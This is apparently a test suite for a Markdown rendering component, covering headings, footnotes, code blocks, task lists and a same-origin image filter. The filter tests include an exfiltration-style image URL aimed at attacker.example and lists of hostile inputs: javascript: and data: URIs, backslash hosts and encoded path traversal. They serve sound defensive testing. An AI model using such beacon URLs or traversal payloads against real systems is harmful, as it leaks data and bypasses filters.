import { createElement } from "react";

import { renderToStaticMarkup } from "react-dom/server";

import assert from "node:assert/strict";
import test from "node:test";

// Markdown renders agent and target text. An image there is fetched by the operator's
// browser as soon as it renders, so off-origin images must become links instead.
const md = await import("@/components/markdown");

function render(text) {
  return renderToStaticMarkup(createElement(md.Markdown, { text }));
}

test("the report outline can use real headings without splitting the Markdown document", () => {
  const text = [
    "Preamble with [a reference][link].",
    "",
    "# Title",
    "## **Summary** ##",
    "~~~",
    "## In a fence",
    "~~~",
    "",
    "    ## In an indented block",
    "",
    "  ### First",
    "### First",
    "###NoSpace",
    "",
    "Appendix",
    "--------",
    "",
    "[link]: https://example.com/",
    "",
    "````",
    "```",
    "## Still fenced",
    "End of report.",
  ].join("\r\n");
  const html = renderToStaticMarkup(createElement(md.Markdown, { text, semanticHeadings: true }));
  assert.deepEqual(html.match(/<h[1-6]>/g), ["<h1>", "<h2>", "<h3>", "<h3>", "<h2>"]);
  assert.match(html, /Preamble with <a [^>]*href="https:\/\/example.com\/"/);
  assert.match(html, /## In a fence/);
  assert.match(html, /## Still fenced\r?\nEnd of report\./);
  assert.doesNotMatch(render(text), /<h[1-4]>/);
});

test("footnotes and return links stay in the same Markdown block and tab", () => {
  const text = "Note[^1] again[^1]. [More](https://example.com/)\n\n[^1]: Details.";
  const html = renderToStaticMarkup(
    createElement(
      "main",
      null,
      createElement(md.Markdown, { text }),
      createElement(md.Markdown, { text, semanticHeadings: true }),
    ),
  );
  const ids = [...html.matchAll(/ id="([^"]+)"/g)].map((match) => match[1]);
  assert.equal(new Set(ids).size, ids.length);
  const blocks = html.match(/<p [^>]*>Note[\s\S]*?<\/section>/g);
  assert.equal(blocks?.length, 2);
  for (const block of blocks) {
    const links = block.match(/<a [^>]*data-footnote-(?:ref|backref)[^>]*>/g);
    assert.equal(links?.length, 4);
    for (const link of links) {
      assert.doesNotMatch(link, /target="_blank"/);
      const target = link.match(/href="#([^"]+)"/)[1];
      assert.ok(block.includes(` id="${target}"`));
    }
    const label = block.match(/aria-describedby="([^"]+)"/)[1];
    assert.ok(block.includes(` id="${label}"`));
    assert.match(block, /<a [^>]*target="_blank"[^>]*href="https:\/\/example\.com\/"/);
  }
});

test("an external image renders as a link with its alt text and URL, not an <img>", () => {
  const url = "https://attacker.example/leak?data=SECRET";
  const html = render(`see ![beacon](${url})`);
  assert.doesNotMatch(html, /<img/);
  assert.match(html, /<a [^>]*href="https:\/\/attacker\.example\/leak\?data=SECRET"/);
  assert.match(html, /beacon/);
  assert.match(html, /attacker\.example\/leak\?data=SECRET<\/span>/);
});

test("same-origin images under /api/ and /uploads/ render", () => {
  assert.match(
    render("![shot](/api/tasks/1/files/a.png)"),
    /<img [^>]*src="\/hunt\/api\/tasks\/1\/files\/a\.png"[^>]*alt="shot"/,
  );
  assert.match(render("![up](/uploads/x.png?v=2)"), /<img [^>]*src="\/hunt\/uploads\/x\.png\?v=2"/);
});

test("tricky image URLs do not render an <img>", () => {
  for (const src of [
    "//evil.example/api/x.png",
    "/\\evil.example/api/x.png",
    "http://evil.example/api/x.png",
    "javascript:alert(1)",
    "data:image/png;base64,AAAA",
    "/api/../evil.png",
    "/uploads/../../evil.png",
    "/api/%2e%2e/evil.png",
    "/api/..%2fevil.png",
    "/api/..%2Fevil.png",
    "/uploads/%5c..%5cevil.png",
    "/apix/a.png",
    "/static/a.png",
    "/logo.png",
    "/hunt/logo.png",
    "/hunts/api/a.png",
  ]) {
    assert.doesNotMatch(render(`![a](${src})`), /<img/, src);
  }
});

test("sameOriginImageSrc allows only same-origin /api/ and /uploads/ paths", () => {
  const origin = "http://127.0.0.1:8080";
  const allow = md.sameOriginImageSrc;
  assert.equal(allow("/api/a.png", origin), "/hunt/api/a.png");
  assert.equal(allow("/hunt/api/a.png", origin), "/hunt/api/a.png");
  assert.equal(allow("/hunt/../api/a.png", origin), "/hunt/api/a.png");
  assert.equal(allow("/uploads/a.png#x", origin), "/hunt/uploads/a.png#x");
  assert.equal(allow("http://127.0.0.1:8080/api/a.png", origin), "/hunt/api/a.png");
  assert.equal(allow("/uploads/../api/a.png", origin), "/hunt/api/a.png");
  assert.equal(allow("/api/a.png", undefined), "/hunt/api/a.png");

  for (const src of [
    undefined,
    "",
    "http://127.0.0.1:8081/api/a.png",
    "https://127.0.0.1:8080/api/a.png",
    "http://127.0.0.1:8080/logo.png",
    "//127.0.0.2/api/a.png",
    "/\t/evil.example/api/a.png",
    "/\\evil.example/api/a.png",
    "\\\\evil.example/api/a.png",
    "/api\\..\\..\\evil.png",
    "javascript:alert(1)",
    "data:image/png;base64,AAAA",
    `blob:${origin}/0b6e6c1e-0000-4000-8000-000000000000`,
    "/api/..%2f..%2fevil.png",
    "http://user:pass@127.0.0.1:8080/api/a.png",
    "http://user@127.0.0.1:8080/api/a.png",
  ]) {
    assert.equal(allow(src, origin), undefined, String(src));
  }
  // Without a known page origin an absolute URL is never trusted.
  assert.equal(allow("http://127.0.0.1:8080/api/a.png", undefined), undefined);
});

test("untagged and indented code blocks render as block code instead of inline code", () => {
  const untagged = render("```\n1. Send POST /api/login\n2. Observe 200 OK\n```");
  assert.match(
    untagged,
    /<pre [^>]*><code class="block font-mono text-xs">1\. Send POST \/api\/login\n2\. Observe 200 OK\n<\/code><\/pre>/,
  );
  assert.doesNotMatch(untagged, /px-1 py-0\.5/);
  assert.doesNotMatch(untagged, /break-all/);

  const singleLine = render("```\ncurl https://target.example/health\n```");
  assert.match(
    singleLine,
    /<pre [^>]*><code class="block font-mono text-xs">curl https:\/\/target\.example\/health\n<\/code><\/pre>/,
  );

  const indented = render("    step 1\n    step 2\n");
  assert.match(indented, /<pre [^>]*><code class="block font-mono text-xs">step 1\nstep 2\n<\/code><\/pre>/);

  const tagged = render("```http\nGET / HTTP/1.1\n```");
  assert.match(
    tagged,
    /<pre [^>]*><code class="block font-mono text-xs language-http">GET \/ HTTP\/1\.1\n<\/code><\/pre>/,
  );

  const inline = render("Run `curl -i` on the host");
  assert.match(
    inline,
    /<p [^>]*>Run <code class="break-all rounded bg-muted px-1 py-0\.5 font-mono text-\[0\.85em\]">curl -i<\/code> on the host<\/p>/,
  );
});

test("a GFM checkbox keeps the list styles for numbered steps and ordinary bullets", () => {
  const ordered = render("4. [x] Draft\n5. Review");
  assert.match(ordered, /<ol [^>]*class="[^"]*list-decimal[^"]*"/);
  assert.match(ordered, /<ol [^>]*start="4"/);
  assert.match(ordered, /<input type="checkbox" [^>]*checked=""/);

  const unordered = render("- [ ] Draft\n- Review");
  assert.match(unordered, /<ul [^>]*class="[^"]*list-disc[^"]*"/);
  assert.match(unordered, /<ul [^>]*class="[^"]*contains-task-list[^"]*"/);
  assert.match(unordered, /\.task-list-item\]:list-none/);
  assert.match(unordered, /<li class="task-list-item"><label><input type="checkbox"/);
  assert.match(unordered, /<li>Review<\/li>/);
});

test("GFM checkbox labels include formatting but not nested tasks or following paragraphs", () => {
  const tight = render("- [ ] Pack **lunch**\n  - [x] Bring water\n- Plain");
  assert.match(tight, /<label><input type="checkbox" disabled=""\/> Pack <strong [^>]+>lunch<\/strong>\s*<\/label>/);
  assert.match(tight, /<label><input type="checkbox" disabled="" checked=""\/> Bring water<\/label>/);
  assert.match(tight, /<li>Plain<\/li>/);

  const loose = render("1. [x] First\n\n   Details.\n\n2. [ ] Second");
  assert.match(loose, /<p [^>]+><label><input [^>]+> First<\/label><\/p>/);
  assert.match(loose, /<p [^>]+>Details\.<\/p>/);
  assert.match(loose, /<label><input [^>]+> Second<\/label>/);
});

test("a following HTML block stays outside the task label, while inline breaks stay inside", () => {
  const block = render("- [ ] Parent\n  <div>Details</div>");
  assert.match(block, / Parent<\/label>\s*&lt;div&gt;Details&lt;\/div&gt;/);
  const inline = render("- [ ] **First**\n  *second*  \n  third");
  assert.match(inline, /First<\/strong>\s*<em>second<\/em><br\/>\s*third<\/label>/);
});
